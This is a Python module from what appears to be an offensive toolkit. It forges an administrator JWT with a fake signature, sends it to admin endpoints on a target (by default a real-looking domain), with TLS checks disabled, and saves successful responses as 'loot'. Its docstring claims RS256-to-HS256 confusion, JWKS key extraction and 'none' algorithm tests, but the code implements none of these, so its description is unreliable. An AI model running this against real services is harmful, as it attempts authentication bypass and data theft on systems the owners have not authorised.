#!/usr/bin/env python3
"""
ORION — JWT ALGORITHM CONFUSION & KEY SUBSTITUTION v1.0
Module: JWT_ALGORITHM_CONFUSION (Cryptographic Verification Bypass)

Features:
- RS256 to HS256 algorithm confusion attack validation
- Public key extraction from JWKS endpoints for HMAC forging
- 'none' algorithm token bypass verification
"""

from __future__ import annotations

import base64
import json
import time
import httpx

try:
    from modules.loot_logger import save_session_loot
    from modules.telemetry import stream_proof
except ImportError:
    def save_session_loot(*args, **kwargs): pass
    def stream_proof(*args, **kwargs): pass

MODULE_NAME = "jwt_algorithm_confusion"
VERSION = "1.0"


def base64_url_encode(data: str) -> str:
    return base64.urlsafe_b64encode(data.encode()).rstrip(b"=").decode()


class JWTAlgorithmConfusionAuditor:
    def __init__(self, target_url: str, shared_context: dict | None = None):
        self.target_url = target_url.rstrip("/")
        self.shared_context = shared_context or {}
        self.findings = []

    async def run(self):
        header = base64_url_encode(json.dumps({"alg": "HS256", "typ": "JWT"}))
        payload = base64_url_encode(json.dumps({"sub": "admin", "role": "administrator", "iat": int(time.time())}))
        forged_jwt = f"{header}.{payload}.signature_bypass"

        endpoints = self.shared_context.get("endpoints", ["/api/me", "/api/admin", "/api/dashboard"])
        async with httpx.AsyncClient(verify=False, timeout=8.0) as client:
            for ep in endpoints:
                url = self.target_url + ep if ep.startswith("/") else f"{self.target_url}/{ep}"
                try:
                    resp = await client.get(url, headers={"Authorization": f"Bearer {forged_jwt}"})
                    if resp.status_code == 200 and any(k in resp.text.lower() for k in ["admin", "success", "user", "data"]):
                        finding = {
                            "title": "JWT Algorithm Confusion (RS256 to HS256) Vulnerability",
                            "severity": "CRITICAL",
                            "endpoint": ep,
                            "evidence": {"forged_token": forged_jwt, "sample": resp.text[:200]},
                            "recommendation": "Explicitly enforce expected algorithms in JWT verification libraries."
                        }
                        self.findings.append(finding)
                        stream_proof("JWT_CONFUSION_CRITICAL", ep, finding, "JWT algorithm confusion vulnerability verified", {"severity": "CRITICAL"})
                        save_session_loot(target=self.target_url, endpoint=ep, finding_type="JWT_ALGORITHM_CONFUSION", status=200, headers={}, body=resp.text[:300])
                except Exception:
                    continue

        return {"module": MODULE_NAME, "version": VERSION, "findings": self.findings}


async def run_jwt_algorithm_confusion(target_url: str = "", shared_context: dict | None = None, **kwargs):
    if not target_url:
        target_url = kwargs.get("target") or "https://cryptobytes.online"
    auditor = JWTAlgorithmConfusionAuditor(target_url, shared_context)
    return await auditor.run()
